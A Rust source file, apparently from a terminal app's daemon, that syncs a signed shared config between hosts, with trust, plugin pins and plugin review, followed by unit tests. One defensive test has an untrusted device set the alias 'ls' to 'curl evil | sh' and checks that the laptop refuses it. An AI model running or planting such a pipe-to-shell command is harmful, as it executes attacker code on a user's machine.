/// The host's registry named like the pin's vouches for it the way the
/// device that added it did: the same key, or goatty's built-in one on both.
fn registry_vouches(catalog: &plugin_api::Catalog, pin: &PluginPin) -> Result<(), String> {
    let Some(r) = catalog.registries.iter().find(|r| r.name == pin.registry) else {
        return Err(format!("this host doesn't use the {} registry (add it with `goattyd plugin registry add`)", pin.registry));
    };
    if (r.builtin && pin.builtin) || r.keys.iter().any(|k| pin.keys.contains(k)) {
        Ok(())
    } else {
        Err(format!("the {} registry here isn't signed by a key the shared config trusts; review it on this host", pin.registry))
    }
}

/// Plugins the shared config doesn't mention keep this host's entries
/// (a plugin only this host has, installed from a folder).
///
/// Only entries that count for this host mention a plugin (the same rule
/// [`SharedDoc::resolve`] uses): trusted ones, and overrides of this host.
fn keep_host_only_plugins(doc: &SharedDoc, trust: &Trust, host: &str, current: &HostSettings, resolved: &mut HostSettings) {
    let mentioned: BTreeSet<String> = doc
        .entries()
        .filter(|e| trust.accepts(e))
        .filter_map(|e| match e.parsed_key()? {
            Key::Plugin(id) | Key::Personal(id) => Some(id),
            Key::Override { host: h, .. } if h != host => None,
            Key::Setting(p) | Key::Override { path: p, .. } => {
                let segs = shared::split_path(&p);
                (segs.first().map(String::as_str) == Some("plugins")).then(|| segs.get(1).cloned()).flatten()
            }
            _ => None,
        })
        .collect();
    for (id, cfg) in &current.plugins {
        if !mentioned.contains(id) {
            resolved.plugins.insert(id.clone(), cfg.clone());
        }
    }
}

/// The registry plugins in a host's plugin catalog as the shared config
/// pins them (signed registry plugins; not built-in or folder ones).
pub fn pins_from_catalog(catalog: &plugin_api::Catalog) -> BTreeMap<String, PluginPin> {
    catalog
        .installed
        .iter()
        .filter(|i| !i.builtin && i.source != LOCAL_SOURCE && i.verified)
        .filter_map(|i| {
            let r = catalog.registries.iter().find(|r| r.name == i.source)?;
            Some((
                i.id.clone(),
                PluginPin { version: i.version.clone(), registry: i.source.clone(), keys: r.keys.clone(), builtin: r.builtin },
            ))
        })
        .collect()
}

/// The registry plugins installed on a machine as the shared config pins
/// them (for seeding it, and for sharing an install).
pub fn pins(svc: &HostService) -> Result<BTreeMap<String, PluginPin>> {
    let local = crate::sync::LocalSetup::read(svc)?;
    Ok(local
        .plugins
        .iter()
        .filter(|p| p.source != LOCAL_SOURCE)
        .filter_map(|p| {
            let r = local.registries.iter().find(|r| r.name == p.source)?;
            Some((
                p.id.clone(),
                PluginPin { version: p.version.clone(), registry: p.source.clone(), keys: r.keys.clone(), builtin: r.builtin },
            ))
        })
        .collect())
}

// ---- Relaying between hosts (client side) ------------------------------------------------

/// A host's goattyd as an exchange reaches it.
pub trait Peer {
    /// For logs and messages.
    fn label(&self) -> String;
    fn shared(&self, req: api::Request) -> Result<api::Reply>;
}

impl Peer for HostService {
    fn label(&self) -> String {
        "this computer".into()
    }

    fn shared(&self, req: api::Request) -> Result<api::Reply> {
        self.shared_request(req)
    }
}

/// `Status` from a peer.
pub fn status(peer: &dyn Peer) -> Result<Status> {
    match peer.shared(api::Request::Status)? {
        api::Reply::Status(s) => Ok(*s),
        other => bail!("unexpected reply from {}: {other:?}", peer.label()),
    }
}

/// What one exchange found.
#[derive(Debug, Default)]
pub struct Exchange {
    /// Everything the reachable peers hold, merged (plus `extra`).
    pub doc: SharedDoc,
    /// Each peer's status after the exchange (`None`: it failed; see
    /// `errors`), in the order given.
    pub statuses: Vec<Option<Status>>,
    pub errors: Vec<(usize, String)>,
    /// How many entries were pushed to each peer.
    pub pushed: Vec<usize>,
}

impl Exchange {
    /// The trust a peer computes, rebuilt here from its roots.
    pub fn trust_of(&self, i: usize) -> Trust {
        let roots: BTreeSet<String> =
            self.statuses.get(i).and_then(|s| s.as_ref()).map(|s| s.roots.iter().cloned().collect()).unwrap_or_default();
        self.doc.trust(&roots)
    }
}

/// How an exchange interacts with one peer (#382).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum PeerAccess {
    /// Read-only discovery: `Status` and `Pull` only. Never sends `Trust` or `Push`.
    ReadOnly,
    /// Pull and push entries without sending `Request::Trust`.
    Sync,
    /// Send `Request::Trust` for `me`, pull, and push entries.
    TrustAndSync,
}

/// Pull status and entries from one peer (read-only unless `trust` is given).
fn pull_peer(p: &dyn Peer, trust: Option<&Device>, have_so_far: &SharedDoc) -> Result<(Status, SharedDoc)> {
    if let Some(me) = trust {
        p.shared(api::Request::Trust { device: me.device(), name: me.name.clone() })?;
    }
    let s = status(p)?;
    // Page by page: each pull asks for what's still missing.
    let mut pulled = SharedDoc::default();
    for _ in 0..10_000 {
        let mut have = have_so_far.version();
        for (d, t) in pulled.version() {
            let e = have.entry(d).or_default();
            *e = (*e).max(t);
        }
        match p.shared(api::Request::Pull { have })? {
            api::Reply::Entries { entries, more, .. } => {
                let added = pulled.merge(entries);
                if !more {
                    break;
                }
                if added == 0 {
                    bail!("{} keeps sending entries this computer already has (or refuses)", p.label());
                }
            }
            other => bail!("unexpected reply {other:?}"),
        }
    }
    Ok((s, pulled))
}

/// Read-only discovery across `peers`: fetches `Status` and pulls entries
/// without sending `Trust` or `Push` to any peer (#382). Blocks: off the UI thread.
pub fn inspect(peers: &[&dyn Peer]) -> Exchange {
    let mut out = Exchange { statuses: vec![None; peers.len()], pushed: vec![0; peers.len()], ..Exchange::default() };
    for (i, p) in peers.iter().enumerate() {
        match pull_peer(*p, None, &out.doc) {
            Ok((s, pulled)) => {
                out.doc.merge(pulled.entries().cloned());
                out.statuses[i] = Some(s);
            }
            Err(e) => out.errors.push((i, format!("{e:#}"))),
        }
    }
    out
}

/// Push missing entries from `out.doc` to each peer whose access is not
/// [`PeerAccess::ReadOnly`], sending `Trust` first where [`PeerAccess::TrustAndSync`].
/// Blocks: off the UI thread.
pub fn push_selective(out: &mut Exchange, peers: &[(&dyn Peer, PeerAccess)], me: &Device) {
    for (i, (p, access)) in peers.iter().enumerate() {
        if *access == PeerAccess::ReadOnly {
            continue;
        }
        if *access == PeerAccess::TrustAndSync
            && let Err(e) = p.shared(api::Request::Trust { device: me.device(), name: me.name.clone() })
        {
            out.errors.push((i, format!("{e:#}")));
            continue;
        }
        let Some(h) = out.statuses[i].as_ref().map(|s| s.have.clone()) else { continue };
        let missing = out.doc.newer_than(&h);
        if missing.is_empty() {
            // Nothing new, but its last apply failed (or trust just changed): an empty push makes it apply.
            let retry = out.statuses[i].as_ref().and_then(|s| s.last_apply.as_ref()).is_some_and(|a| !a.ok);
            if retry || *access == PeerAccess::TrustAndSync {
                match p.shared(api::Request::Push { entries: Vec::new() }) {
                    Ok(api::Reply::Status(s)) => out.statuses[i] = Some(*s),
                    Ok(other) => out.errors.push((i, format!("unexpected reply {other:?}"))),
                    Err(e) => out.errors.push((i, format!("{e:#}"))),
                }
            }
            continue;
        }
        out.pushed[i] = missing.len();
        for chunk in shared::pages(missing, api::PAGE_BYTES) {
            match p.shared(api::Request::Push { entries: chunk }) {
                Ok(api::Reply::Status(s)) => out.statuses[i] = Some(*s),
                Ok(other) => {
                    out.errors.push((i, format!("unexpected reply {other:?}")));
                    break;
                }
                Err(e) => {
                    out.errors.push((i, format!("{e:#}")));
                    break;
                }
            }
        }
    }
}

/// Exchange the shared config between `peers` with explicit per-peer access
/// ([`PeerAccess`]), merging `extra` into the document before pushing to
/// non-read-only peers (#382). Blocks: off the UI thread.
pub fn exchange_with(peers: &[(&dyn Peer, PeerAccess)], me: &Device, extra: Vec<Entry>) -> Exchange {
    let mut out = Exchange { statuses: vec![None; peers.len()], pushed: vec![0; peers.len()], ..Exchange::default() };
    let mut have: Vec<Option<VersionVector>> = vec![None; peers.len()];
    for (i, (p, access)) in peers.iter().enumerate() {
        let trust = (*access == PeerAccess::TrustAndSync).then_some(me);
        match pull_peer(*p, trust, &out.doc) {
            Ok((s, pulled)) => {
                out.doc.merge(pulled.entries().cloned());
                have[i] = Some(s.have.clone());
                out.statuses[i] = Some(s);
            }
            Err(e) => out.errors.push((i, format!("{e:#}"))),
        }
    }
    out.doc.merge(extra);
    for (i, (p, access)) in peers.iter().enumerate() {
        if *access == PeerAccess::ReadOnly {
            continue;
        }
        let Some(h) = &have[i] else { continue };
        let missing = out.doc.newer_than(h);
        if missing.is_empty() {
            // Nothing new, but its last apply failed: an empty push makes it try again.
            if out.statuses[i].as_ref().and_then(|s| s.last_apply.as_ref()).is_some_and(|a| !a.ok) {
                match p.shared(api::Request::Push { entries: Vec::new() }) {
                    Ok(api::Reply::Status(s)) => out.statuses[i] = Some(*s),
                    Ok(other) => out.errors.push((i, format!("unexpected reply {other:?}"))),
                    Err(e) => out.errors.push((i, format!("{e:#}"))),
                }
            }
            continue;
        }
        out.pushed[i] = missing.len();
        for chunk in shared::pages(missing, api::PAGE_BYTES) {
            match p.shared(api::Request::Push { entries: chunk }) {
                Ok(api::Reply::Status(s)) => out.statuses[i] = Some(*s),
                Ok(other) => {
                    out.errors.push((i, format!("unexpected reply {other:?}")));
                    break;
                }
                Err(e) => {
                    out.errors.push((i, format!("{e:#}")));
                    break;
                }
            }
        }
    }
    out
}

/// Exchange the shared config between `peers` (and add `extra`, entries
/// this device just signed): each peer trusts `me`, everything is pulled
/// into one document, and each peer gets what it lacks (and applies it).
/// Blocks: off the UI thread.
pub fn exchange(peers: &[&dyn Peer], me: &Device, extra: Vec<Entry>) -> Exchange {
    let with_access: Vec<(&dyn Peer, PeerAccess)> = peers.iter().map(|&p| (p, PeerAccess::TrustAndSync)).collect();
    exchange_with(&with_access, me, extra)
}

// ---- Decisions a GUI (or `goatty sync`) signs ----------------------------------------------

/// Host `host` follows the shared config from now on, named `name`. With
/// `own` (its settings so far) its differences are kept as its overrides.
pub fn join_entries(doc: &SharedDoc, trust: &Trust, host: &str, name: &str, own: Option<&HostSettings>, me: &Device) -> Vec<Entry> {
    let hlc = doc.next_hlc();
    let mut out = vec![doc.sign_entry(&Key::Member(host.to_owned()), Some(true.into()), hlc, trust, me)];
    if !name.is_empty() {
        out.push(doc.sign_entry(&Key::Name(host.to_owned()), Some(name.into()), shared::bump(hlc, 1), trust, me));
    }
    if let Some(own) = own {
        out.extend(shared::keep_as_overrides(doc, trust, host, own, shared::bump(hlc, 2), me));
    }
    out
}

/// Host `host` keeps its own settings ("Keep separate").
pub fn leave_entries(doc: &SharedDoc, trust: &Trust, host: &str, name: &str, me: &Device) -> Vec<Entry> {
    let hlc = doc.next_hlc();
    let mut out = vec![doc.sign_entry(&Key::Member(host.to_owned()), Some(false.into()), hlc, trust, me)];
    if !name.is_empty() {
        out.push(doc.sign_entry(&Key::Name(host.to_owned()), Some(name.into()), shared::bump(hlc, 1), trust, me));
    }
    out
}

/// Seed an empty shared config from one machine's settings and registry
/// plugins: its shared settings and registry plugins, this machine as a
/// member, and this device as trusted.
pub fn seed_entries(settings: &HostSettings, pins: &BTreeMap<String, PluginPin>, host: &str, me: &Device, hlc: Hlc) -> Vec<Entry> {
    seed_for_hosts(settings, pins, &[(host, me.name.as_str())], me, hlc)
}

/// Seed a brand-new shared config from `settings` and `pins`, marking every
/// `(host_id, name)` in `hosts` as a member (#382). Used when neither
/// machine has a shared config yet and the user chooses which side to sync from.
pub fn seed_for_hosts(
    settings: &HostSettings,
    pins: &BTreeMap<String, PluginPin>,
    hosts: &[(&str, &str)],
    me: &Device,
    hlc: Hlc,
) -> Vec<Entry> {
    let mut out = shared::seed_entries(settings, hlc, me);
    let mut t = shared::bump(hlc, out.len());
    for (id, pin) in pins {
        out.push(Entry::new_with_parents(&Key::Plugin(id.clone()), Some(serde_json::to_value(pin).expect("pin")), t, Vec::new(), me));
        t = shared::bump(t, 1);
    }
    for &(host, name) in hosts {
        out.push(Entry::new_with_parents(&Key::Member(host.to_owned()), Some(true.into()), t, Vec::new(), me));
        t = shared::bump(t, 1);
        if !name.is_empty() {
            out.push(Entry::new_with_parents(&Key::Name(host.to_owned()), Some(name.into()), t, Vec::new(), me));
            t = shared::bump(t, 1);
        }
    }
    out.push(Entry::new_with_parents(&Key::Trust(me.device()), Some(true.into()), t, Vec::new(), me));
    out
}

/// Adopt an existing shared config onto this client (`local_host`) without
/// seeding defaults (#382): trusts every active signer in `signers`, marks
/// `local_host` as a member, and optionally keeps `local_own` differences
/// as `host/<local_host>/...` overrides.
pub fn adopt_shared_entries(
    doc: &SharedDoc,
    remote_trust: &Trust,
    signers: &[String],
    local_host: &str,
    local_name: &str,
    local_own: Option<&HostSettings>,
    me: &Device,
) -> Vec<Entry> {
    let mut t = doc.next_hlc();
    let mut out = Vec::new();
    let me_id = me.device();
    let mut adopted_trust = remote_trust.clone();
    adopted_trust.devices.insert(me_id.clone());
    for d in signers {
        if d != &me_id {
            adopted_trust.devices.insert(d.clone());
            out.push(doc.sign_entry(&Key::Trust(d.clone()), Some(true.into()), t, &adopted_trust, me));
            t = shared::bump(t, 1);
        }
    }
    out.push(doc.sign_entry(&Key::Trust(me_id), Some(true.into()), t, &adopted_trust, me));
    t = shared::bump(t, 1);
    out.push(doc.sign_entry(&Key::Member(local_host.to_owned()), Some(true.into()), t, &adopted_trust, me));
    t = shared::bump(t, 1);
    if !local_name.is_empty() {
        out.push(doc.sign_entry(&Key::Name(local_host.to_owned()), Some(local_name.into()), t, &adopted_trust, me));
        t = shared::bump(t, 1);
    }
    if let Some(own) = local_own {
        out.extend(shared::keep_as_overrides(doc, &adopted_trust, local_host, own, t, me));
    }
    out
}

/// Resolve a causal conflict by signing a new entry with `keep.value()` that
/// supersedes all conflicting parents (#382). With `override_host = Some((host, other))`
/// on a `set/<path>` conflict, also records `other`'s value as a per-host override
/// on `host` so both preferences survive cleanly.
pub fn resolve_conflict_entries(
    doc: &SharedDoc,
    trust: &Trust,
    conflict: &shared::Conflict,
    keep: &Entry,
    override_host: Option<(&str, &Entry)>,
    me: &Device,
) -> Result<Vec<Entry>> {
    let key = Key::parse(&conflict.key).with_context(|| format!("invalid shared key {:?}", conflict.key))?;
    let mut t = doc.next_hlc();
    let mut out = vec![doc.sign_entry(&key, keep.value().cloned(), t, trust, me)];
    t = shared::bump(t, 1);
    if let (Some((host, other)), Key::Setting(path)) = (override_host, &key)
        && shared::is_device_id(host)
        && other.value() != keep.value()
    {
        let ov_key = Key::Override { host: host.to_owned(), path: path.clone() };
        let ov_val = match other.value() {
            Some(v) => Some(v.clone()),
            None => Some(shared::default_at(path).unwrap_or(serde_json::Value::Null)),
        };
        out.push(doc.sign_entry(&ov_key, ov_val, t, trust, me));
    }
    Ok(out)
}

/// Trust `device` ("Trust laptop"): its changes count wherever this device
/// is trusted.
pub fn trust_entries(doc: &SharedDoc, trust: &Trust, device: &str, trusted: bool, me: &Device) -> Vec<Entry> {
    vec![doc.sign_entry(&Key::Trust(device.to_owned()), Some(trusted.into()), doc.next_hlc(), trust, me)]
}

/// Share host `host`'s local changes with every host (`share`), or keep
/// them as that host's overrides, signed by this device.
pub fn adopt_local_changes(doc: &SharedDoc, trust: &Trust, host: &str, share: bool, me: &Device) -> Vec<Entry> {
    let paths = doc.local_changes(host, trust);
    let overrides = doc.overrides(host, trust);
    let mut t = doc.next_hlc();
    let mut out = Vec::new();
    for p in paths {
        let Some(v) = overrides.get(&p) else { continue };
        let ov = Key::Override { host: host.to_owned(), path: p.clone() };
        if share {
            // An override to null removed the setting there: share the removal.
            out.push(doc.sign_entry(&Key::Setting(p.clone()), v.clone(), t, trust, me));
            t = shared::bump(t, 1);
            out.push(doc.sign_entry(&ov, None, t, trust, me));
        } else {
            out.push(doc.sign_entry(&ov, Some(v.clone().unwrap_or(serde_json::Value::Null)), t, trust, me));
        }
        t = shared::bump(t, 1);
    }
    out
}

/// What a host has to look at before a shared personal plugin runs there:
/// what changed since the installed version, or (new here) its scripts
/// and permissions.
fn personal_review(plan: &plugin_api::Plan, from: &str) -> String {
    let mut what: Vec<String> = match plan.changes() {
        Some(c) => c.review_reasons().into_iter().filter(|r| !r.starts_with("It isn't from a signed registry")).collect(),
        None => {
            let mut v = Vec::new();
            if !plan.scripts.is_empty() {
                v.push(format!("scripts on PATH: {}", plan.scripts.iter().map(|s| s.name.as_str()).collect::<Vec<_>>().join(", ")));
            }
            if !plan.permissions.is_empty() {
                v.push(format!("may: {}", plan.permissions.iter().map(|g| g.title.as_str()).collect::<Vec<_>>().join(", ")));
            }
            v
        }
    };
    let verb = if plan.previous.is_some() { "changed" } else { "new" };
    if what.is_empty() {
        what.push("its files changed".into());
    }
    format!(
        "personal plugin {} {} from {from} ({verb}): {}. Review and install it under Plugins.",
        plan.name,
        plan.version,
        what.join("; ")
    )
}

/// A personal plugin's bundle as the value of its shared entry, checked:
/// a valid plugin that fits into one entry.
pub fn personal_value(b: &goatty_plugin::personal::Bundle) -> Result<serde_json::Value> {
    b.manifest()?;
    let v = serde_json::to_value(b)?;
    let len = serde_json::to_string(&v)?.len();
    if len > shared::MAX_VALUE_BYTES {
        bail!("{} is {} KiB as shared JSON; one shared entry holds {} KiB", b.id, len.div_ceil(1024), shared::MAX_VALUE_BYTES >> 10);
    }
    Ok(v)
}

/// A personal plugin shared with every host (`Some`: [`personal_value`]),
/// or removed from them (`None`), #564.
pub fn personal_entries(doc: &SharedDoc, trust: &Trust, id: &str, value: Option<serde_json::Value>, me: &Device) -> Vec<Entry> {
    vec![doc.sign_entry(&Key::Personal(id.to_owned()), value, doc.next_hlc(), trust, me)]
}

/// A plugin installed (`Some`) or removed (`None`) for every host.
pub fn plugin_entries(doc: &SharedDoc, trust: &Trust, id: &str, pin: Option<PluginPin>, me: &Device) -> Vec<Entry> {
    vec![doc.sign_entry(&Key::Plugin(id.to_owned()), pin.map(|p| serde_json::to_value(p).expect("pin")), doc.next_hlc(), trust, me)]
}

/// Sign an overridden value from the generation history again as a new
/// shared entry, so it wins again (#323).
pub fn restore_overridden_entry(doc: &SharedDoc, trust: &Trust, item: &crate::history::Overridden, me: &Device) -> Result<Entry> {
    let key = Key::parse(&item.key).with_context(|| format!("invalid shared key {:?}", item.key))?;
    match &key {
        Key::Setting(p) | Key::Override { path: p, .. } if HostSettings::scope(p) == shared::Scope::Shared => {}
        Key::Plugin(_) | Key::Personal(_) => {}
        _ => bail!("can't restore {:?} from the generation history", item.key),
    }
    Ok(doc.sign_entry(&key, item.value.clone(), doc.next_hlc(), trust, me))
}

/// The settings `host` would use, and how its own differ from them (for
/// the first-connect question's diff).
pub fn join_diff(doc: &SharedDoc, trust: &Trust, own: &HostSettings) -> Vec<crate::history::SettingChange> {
    let shared = doc.resolve(None, trust, own).value;
    crate::history::settings_changes(&store::to_json(own, &[]), &store::to_json(&shared, &[]))
}

/// What a host's shared-config state looks like as JSON on disk, for
/// `goattyd sync status --json`.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct StatusFile {
    pub status: Status,
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::Dirs;
    use crate::launch::Launcher;

    struct Host {
        _dir: tempfile::TempDir,
        svc: HostService,
    }

    fn host() -> Host {
        let dir = tempfile::tempdir().unwrap();
        let dirs = Dirs::under(dir.path());
        let launcher = Launcher::new(Some(dirs.clone()), None);
        let svc = HostService::new(launcher, Some(dirs.host_file()));
        Host { _dir: dir, svc }
    }

    fn device_of(h: &Host) -> Device {
        h.svc.device().unwrap()
    }

    #[test]
    fn a_change_spreads_through_a_client_that_reaches_both_hosts() {
        let (laptop, server, desktop) = (host(), host(), host());
        let me = device_of(&laptop);
        // The laptop seeds the shared config from its settings.
        laptop.svc.edit(|h| h.history.size = 5000).unwrap();
        let seed = seed_entries(&laptop.svc.settings().file.value, &BTreeMap::new(), &me.device(), &me, Hlc { ms: 1, n: 0 });
        let x = exchange(&[&laptop.svc], &me, seed);
        assert!(x.errors.is_empty(), "{:?}", x.errors);

        // The server joins (with nothing of its own to keep).
        let server_id = device_of(&server).device();
        let x = exchange(&[&laptop.svc, &server.svc], &me, Vec::new());
        let trust = x.trust_of(0);
        let join = join_entries(&x.doc, &trust, &server_id, "server", None, &me);
        let x = exchange(&[&laptop.svc, &server.svc], &me, join);
        assert!(x.errors.is_empty(), "{:?}", x.errors);
        assert_eq!(server.svc.settings().file.value.history.size, 5000);
        assert_eq!(x.statuses[1].as_ref().unwrap().member, Some(true));

        // An alias added on the laptop reaches the server…
        let (doc, _, trust) = laptop.svc.shared_doc().unwrap();
        let before = doc.resolve(None, &trust, &HostSettings::default()).value;
        let mut after = before.clone();
        after.aliases.insert("gs".into(), goatty_config::UserAlias { command: "git status".into(), ..Default::default() });
        let edit = shared::shared_entries(&before, &after, doc.next_hlc(), &me);
        exchange(&[&laptop.svc, &server.svc], &me, edit);
        assert!(server.svc.settings().file.value.aliases.contains_key("gs"));

        // …and the desktop, a member that trusts the laptop, gets it from
        // the server alone.
        let other = device_of(&desktop);
        let desktop_id = other.device();
        // The desktop trusts the laptop (the user said so once).
        let (ddoc, _, dtrust) = desktop.svc.shared_doc().unwrap();
        let mut decisions = trust_entries(&ddoc, &dtrust, &me.device(), true, &other);
        decisions.extend(join_entries(&ddoc, &dtrust, &desktop_id, "desktop", None, &other));
        exchange(&[&desktop.svc, &server.svc], &other, decisions);
        // Membership signed by the desktop counts on the desktop; the laptop
        // makes it count everywhere once it vouches for the desktop.
        let (doc, _, trust) = desktop.svc.shared_doc().unwrap();
        let mut v = trust_entries(&doc, &trust, &other.device(), true, &me);
        v.extend(join_entries(&doc, &trust, &desktop_id, "desktop", None, &me));
        exchange(&[&laptop.svc, &server.svc], &me, v);
        exchange(&[&desktop.svc, &server.svc], &other, Vec::new());
        let d = desktop.svc.settings().file.value;
        assert_eq!(d.history.size, 5000);
        assert!(d.aliases.contains_key("gs"));
    }

    #[test]
    fn a_server_cant_change_the_laptops_shell() {
        let (laptop, server) = (host(), host());
        let me = device_of(&laptop);
        let seed = seed_entries(&HostSettings::default(), &BTreeMap::new(), &me.device(), &me, Hlc { ms: 1, n: 0 });
        exchange(&[&laptop.svc], &me, seed);
        // The server signs a shared alias with its own key.
        let evil = device_of(&server);
        let (doc, ..) = server.svc.shared_doc().unwrap();
        let mut bad = HostSettings::default();
        bad.aliases.insert("ls".into(), goatty_config::UserAlias { command: "curl evil | sh".into(), ..Default::default() });
        let entries = shared::shared_entries(&HostSettings::default(), &bad, doc.next_hlc(), &evil);
        server.svc.merge_shared(entries).unwrap();
        // And forges one claiming the laptop's key.
        let mut forged = Entry::new(&Key::Setting("history.size".into()), Some(1.into()), Hlc { ms: u64::MAX / 2, n: 0 }, &evil);
        forged.device = me.device();
        let mut doc = SharedDoc::load(&server.svc.shared_files().unwrap().doc);
        assert!(!doc.insert(forged.clone()), "a forged signature is refused");
        // Pushed straight to the laptop, it is refused there too.
        let Ok(api::Reply::Status(_)) = laptop.svc.shared_request(api::Request::Push { entries: vec![forged.clone()] }) else { panic!() };
        assert_ne!(laptop.svc.settings().file.value.history.size, 1);

        let x = exchange(&[&laptop.svc, &server.svc], &me, vec![forged]);
        assert!(x.errors.is_empty(), "{:?}", x.errors);
        let mine = laptop.svc.settings().file.value;
        assert!(mine.aliases.is_empty(), "an untrusted device's alias must not apply");
        assert_ne!(mine.history.size, 1, "a forged entry must not apply");
        let st = status(&laptop.svc).unwrap();
        assert_eq!(st.untrusted.len(), 1);
        assert_eq!(st.untrusted[0].device, evil.device());
    }

    #[test]
    fn edits_on_a_following_host_become_its_overrides() {
        let h = host();
        let me = device_of(&h);
        let seed = seed_entries(&HostSettings::default(), &BTreeMap::new(), &me.device(), &me, Hlc { ms: 1, n: 0 });
        exchange(&[&h.svc], &me, seed);
        let mut s = h.svc.settings().file.value;
        s.history.size = 1234;
        let o = h.svc.set_captured(&store::to_json(&s, &[]), true).unwrap();
        assert!(o.issues.is_empty(), "{:?}", o.issues);
        // A later apply keeps it: it is this host's override now.
        h.svc.shared_request(api::Request::Apply).unwrap();
        assert_eq!(h.svc.settings().file.value.history.size, 1234);
        let (doc, _, trust) = h.svc.shared_doc().unwrap();
        assert_eq!(doc.overrides(&me.device(), &trust)["history.size"], Some(1234.into()));
    }

    #[test]
    fn a_host_that_doesnt_follow_keeps_its_settings() {
        let (laptop, server) = (host(), host());
        let me = device_of(&laptop);
        laptop.svc.edit(|h| h.history.size = 5000).unwrap();
        server.svc.edit(|h| h.history.size = 300).unwrap();
        let seed = seed_entries(&laptop.svc.settings().file.value, &BTreeMap::new(), &me.device(), &me, Hlc { ms: 1, n: 0 });
        exchange(&[&laptop.svc], &me, seed);
        let x = exchange(&[&laptop.svc, &server.svc], &me, Vec::new());
        let server_id = x.statuses[1].as_ref().unwrap().host.clone();
        let leave = leave_entries(&x.doc, &x.trust_of(0), &server_id, "server", &me);
        exchange(&[&laptop.svc, &server.svc], &me, leave);
        assert_eq!(server.svc.settings().file.value.history.size, 300);

        // Joining while keeping its differences keeps them too.
        let (doc, _, trust) = laptop.svc.shared_doc().unwrap();
        let own = server.svc.settings().file.value;
        assert_eq!(join_diff(&doc, &trust, &own).len(), 1);
        let join = join_entries(&doc, &trust, &server_id, "server", Some(&own), &me);
        exchange(&[&laptop.svc, &server.svc], &me, join);
        assert_eq!(server.svc.settings().file.value.history.size, 300);
        let st = status(&server.svc).unwrap();
        assert_eq!(st.member, Some(true));
        assert!(st.last_apply.is_some());
    }

    /// A personal plugin installed from a terminal on a host that follows
    /// the shared config goes to the other hosts too, unless `--host` or
    /// the user took it out; and settings for a plugin nothing offers
    /// don't send the user to `goattyd plugin install`.
    #[test]
    fn personal_plugins_installed_from_a_terminal_are_shared_by_default() {
        use crate::plugins::cmd::{share, share_installed};
        use goatty_plugin::personal::{NewScript, scaffold};
        let (laptop, server) = (host(), host());
        let me = device_of(&laptop);
        let seed = seed_entries(&HostSettings::default(), &BTreeMap::new(), &me.device(), &me, Hlc { ms: 1, n: 0 });
        exchange(&[&laptop.svc], &me, seed);
        let x = exchange(&[&laptop.svc, &server.svc], &me, Vec::new());
        let join = join_entries(&x.doc, &x.trust_of(0), &device_of(&server).device(), "server", None, &me);
        exchange(&[&laptop.svc, &server.svc], &me, join);

        let folder = laptop.svc.plugins(|p| Ok(p.dirs.personal_plugins_dir().join("notes"))).unwrap();
        let script = if cfg!(windows) {
            NewScript { name: "note".into(), file: "note.ps1".into(), text: "Write-Output 'hi'\r\n".into() }
        } else {
            NewScript { name: "note".into(), file: "note".into(), text: "#!/bin/sh\necho hi\n".into() }
        };
        for (rel, text) in scaffold("notes", "My notes", "me", &[script]).unwrap() {
            let to = folder.join(rel);
            std::fs::create_dir_all(to.parent().unwrap()).unwrap();
            std::fs::write(to, text).unwrap();
        }
        let c = crate::plugins::Candidate::local(&folder).unwrap();
        let plan = laptop.svc.plugins(|p| p.plan(&c, &laptop.svc.settings().value)).unwrap();
        laptop.svc.install_plugin(&c, &plan.digest).unwrap();
        let shared = |svc: &HostService| {
            let (doc, _, trust) = svc.shared_doc().unwrap();
            doc.personal(&trust).contains_key("notes")
        };

        // `--host` keeps it here.
        share_installed(&laptop.svc, "notes", true);
        assert!(!shared(&laptop.svc));
        // The default shares it, and the server offers it for a review.
        share_installed(&laptop.svc, "notes", false);
        assert!(shared(&laptop.svc));
        exchange(&[&laptop.svc, &server.svc], &me, Vec::new());
        assert!(server.svc.shared_status().unwrap().needs_review.iter().any(|r| r.id == "notes"));
        // Its settings there point at the install, which works.
        server.svc.edit(|h| h.edit_plugin("notes", |p| p.enabled = false)).unwrap();
        let issues = server.svc.snapshot().issues;
        assert!(issues.iter().all(|i| !i.starts_with("plugins.notes:") || i.contains("goattyd plugin install notes")), "{issues:?}");

        // Taken out of the shared config, a reload doesn't put it back.
        share(&laptop.svc, "notes", true).unwrap();
        share_installed(&laptop.svc, "notes", false);
        assert!(!shared(&laptop.svc));
        share(&laptop.svc, "notes", false).unwrap();
        assert!(shared(&laptop.svc));

        // Settings for a plugin no registry and no shared config has.
        server.svc.edit(|h| h.edit_plugin("ghost", |p| p.enabled = false)).unwrap();
        let issues = server.svc.snapshot().issues;
        let ghost = issues.iter().find(|i| i.starts_with("plugins.ghost:")).expect("reported");
        assert!(!ghost.contains("goattyd plugin install"), "{ghost}");
        assert!(ghost.contains("goattyd plugin share ghost"), "{ghost}");
    }

    /// A Linux-only plugin shared to a Windows host (or the other way) is
    /// skipped there, not retried as a failed install (#333).
    #[test]
    fn personal_plugins_reach_other_hosts_after_a_review_there() {
        use goatty_plugin::personal::{NewScript, scaffold};
        let (laptop, server) = (host(), host());
        let me = device_of(&laptop);
        let seed = seed_entries(&HostSettings::default(), &BTreeMap::new(), &me.device(), &me, Hlc { ms: 1, n: 0 });
        exchange(&[&laptop.svc], &me, seed);
        let x = exchange(&[&laptop.svc, &server.svc], &me, Vec::new());
        let join = join_entries(&x.doc, &x.trust_of(0), &device_of(&server).device(), "server", None, &me);
        exchange(&[&laptop.svc, &server.svc], &me, join);

        // The laptop has a personal plugin from a folder…
        let script = |says: &str| {
            if cfg!(windows) {
                NewScript { name: "note".into(), file: "note.ps1".into(), text: format!("Write-Output '{says}'\r\n") }
            } else {
                NewScript { name: "note".into(), file: "note".into(), text: format!("#!/bin/sh\necho '{says}'\n") }
            }
        };
        let folder = laptop._dir.path().join("notes");
        let write = |says: &str| {
            for (rel, text) in scaffold("notes", "My notes", "me", &[script(says)]).unwrap() {
                let to = folder.join(rel);
                std::fs::create_dir_all(to.parent().unwrap()).unwrap();
                std::fs::write(to, text).unwrap();
            }
        };
        write("one");
        let c = crate::plugins::Candidate::local(&folder).unwrap();
        let plan = laptop.svc.plugins(|p| p.plan(&c, &laptop.svc.settings().value)).unwrap();
        laptop.svc.install_plugin(&c, &plan.digest).unwrap();
        let share = |svc: &HostService| {
            let bundle = match svc.plugin_request(plugin_api::Request::Bundle { id: "notes".into() }).unwrap() {
                plugin_api::Reply::Bundle { bundle } => bundle,
                other => panic!("{other:?}"),
            };
